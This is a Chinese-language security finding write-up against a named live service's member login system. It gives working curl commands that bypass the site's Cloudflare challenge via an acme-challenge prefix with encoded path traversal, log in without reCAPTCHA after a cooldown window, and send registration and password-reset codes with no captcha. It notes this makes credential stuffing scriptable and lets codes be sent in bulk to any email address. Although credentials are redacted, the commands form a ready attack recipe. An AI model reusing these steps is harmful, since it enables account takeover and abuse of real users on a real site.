# SEAGM 会员 SSO：reCAPTCHA 条件性强制 → 零 captcha 自动登录 + 无 captcha 发码

- 目标：member.seagm.com（会员 SSO），会话 Cookie `seagm_store_id`，Domain=.seagm.com
- 归类：auth-validate control（人机验证闸门缺失）；本库归 auth-bypass
- 实测：2026-11-18 12:02–12:19 UTC，finding_id=130（verified / confirmed）

## 0. 前置条件

1. 可直达应用路由（member.seagm.com 裸路径被 Cloudflare Managed Challenge 403 拦住）。
   本环境用：`/.well-known/acme-challenge/` 前缀免挑战 + `%2f..%2f` 编码穿越直达任意应用路由，
   见知识库 `cf-managed-challenge-acme-prefix-encoded-traversal-bypass`（task#6 / finding 46）。
   必须 `curl --noproxy '*' --path-as-is`，且 `--resolve member.seagm.com:443:<CF 边缘 IP>` 直连，
   否则平台代理对该域 HTTPS 会 TLS EOF。
2. 一个自控会员账号（用于证明「拿得到真实登录态」，不要用真实用户）。
3. 理解「风险窗口」：上一轮失败/触控后约 10–15 分钟冷却期，期间 captcha 强制；窗口外不强制。

## 1. 取 csrfToken（会话绑定）

```bash
UA='<浏览器 UA>'
IP=172.66.147.240   # 实测所用 CF 边缘，换环境按 DNS 重新 --resolve
J=$(mktemp)

# 建立 .seagm.com 会话（拿 seagm_store_id）
curl -sS --noproxy '*' --resolve member.seagm.com:443:$IP -A "$UA" -c $J \
  'https://www.seagm.com/' -o /dev/null

# 走 acme 前缀穿越进 register 页，抠 csrfToken
curl -sS --noproxy '*' --path-as-is --resolve member.seagm.com:443:$IP -A "$UA" -b $J \
  'https://member.seagm.com/.well-known/acme-challenge/..%2f..%2fsso%2fregister?action=email' \
  | grep -oE 'id="csrfToken" value="[0-9a-f]+"'
```

判据：200 且页面出现 `<input id="csrfToken" value="<32hex>">`；直接在窗口外/窗口内都可用。
`x-server-id` / `addr-ip` 响应头可确认已打到应用层而非边缘挑战页。

## 2. 对照实验：窗口内 vs 窗口外（这是本条的核心）

窗口内（刚触发过失败/风控）：

```bash
# 2a. 不带任何 captcha 字段
curl -sS --noproxy '*' --path-as-is --resolve member.seagm.com:443:$IP -A "$UA" -b $J \
  -H 'Referer: https://member.seagm.com/sso/login' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "csrfToken=$CSRF" \
  --data 'signin_type=email' \
  --data-urlencode 'account=<REDACTED_EMAIL>' \
  --data-urlencode 'password=<REDACTED_PASSWORD>' \
  'https://member.seagm.com/.well-known/acme-challenge/..%2f..%2fsso%2flogin%2fdo?origin=https%3A%2F%2Fwww.seagm.com%2F'
# 期望（窗口内）：{"text":[["Please verify you are not robot"]],"#recaptcha":"html"}

# 2b. 带伪造 token → 证明服务端真做 siteverify
#     --data 'g-recaptcha-response=03AGdBq24fakeRANDOMtoken'
# 期望：{"text":[["Verification code error"]],"resetReCAPTCHA"}
```

> 注意顺序：窗口内即使**口令正确**也先撞 captcha，说明 captcha 校验在凭据校验之前。

窗口外（冷却结束后，约 10–15 分钟）：

```bash
# 与 2a 完全相同，不带 g-recaptcha-response、不带任何 captcha 字段
# 期望：HTTP 200
#   {"text":[["Login success. Redirecting..."]],"redirect":[["https://www.seagm.com/"]]}
#   Set-Cookie: seagm_store_id=<会话>; path=/; domain=.seagm.com; secure; HttpOnly; SameSite=None
```

实测连续 5 次均成功，desktop / Android(SM-G991B) / iPhone UA、带或不带 Origin 均可。

## 3. 证明拿到的是真实会员态（不是匿名降级页）

```bash
curl -sS --noproxy '*' -b "seagm_store_id=<新会话>" 'https://www.seagm.com/ucp/topup' | grep -iE 'Balance|Top Up|logout'
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' -b "seagm_store_id=<新会话>" \
  'https://www.seagm.com/en-my/coupon/list'
# 期望：200，页面含 Balance / Top Up 与 logout 链接
```

## 4. 发码端点从不校验 captcha

```bash
# 注册发码：g-recaptcha-response 留空
curl -sS --noproxy '*' --path-as-is --resolve member.seagm.com:443:$IP -A "$UA" -b $J \
  -H 'Referer: https://member.seagm.com/sso/register?action=email' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "csrfToken=$CSRF" \
  --data-urlencode 'email=<REDACTED_PROBE_EMAIL>@example.com' \
  --data 'g-recaptcha-response=' \
  'https://member.seagm.com/.well-known/acme-challenge/..%2f..%2fsso%2fregister%2fsend-email'
# 期望：{"text":[["Verification code sent successfully."]]}   ← 无 captcha 门

# 改密发码：同样空 captcha
curl -sS --noproxy '*' --path-as-is --resolve member.seagm.com:443:$IP -A "$UA" -b $J \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "csrfToken=$CSRF" \
  --data-urlencode 'email=nonexistent-probe@example.com' \
  --data 'g-recaptcha-response=' \
  'https://member.seagm.com/.well-known/acme-challenge/..%2f..%2fsso%2freset%2fpassword%2fsend-verify-code'
# 期望：直达业务逻辑（如 "Invalid email and user"），而不是 captcha 错误
```

## 5. 影响与复用面

- 站点唯一反自动化控制（reCAPTCHA）在窗口外等于不存在 → 会员口令强度验证 / 凭据复用验证可脚本化，
  只需在每次触发频控后等待冷却再续，不必解任何 captcha。
- 注册发码与改密发码完全无 captcha → 可批量对任意邮箱发码（注意别轰炸真实用户，仅用自控邮箱验证）。
- 窗口内行为本身也泄露实现细节：captcha 先于凭据校验、服务端真实请求 Google siteverify。

## 6. 失败时的常见原因（按概率排序）

1. **窗口判断错**：刚失败过仍在冷却窗口内 → 回 "Please verify you are not robot"。等 ≥15 分钟再试。
2. **频率控制**：连续 3–5 次同源登录 → "The operation is too frequent, please try again later"，
   之后所有请求都会看起来像「失败」，实际是源 IP 冷却。
3. **没走 acme 前缀**：裸 `/sso/login/do` → Cloudflare 403 challenge（不是应用层拒绝，别误判）。
4. **忘记 `--path-as-is`**：curl 会先归一化 `..%2f`，请求落到别的路径。
5. **csrfToken 与会话不匹配**：csrfToken 绑定 `seagm_store_id`，换会话必须重新取。
6. **用错 origin/referer**：`/sso/login/do?origin=` 保持 `https%3A%2F%2Fwww.seagm.com%2F`。
7. **代理干扰**：本环境平台代理对 member.seagm.com HTTPS 持续 TLS EOF，必须 `--noproxy '*'` 直连。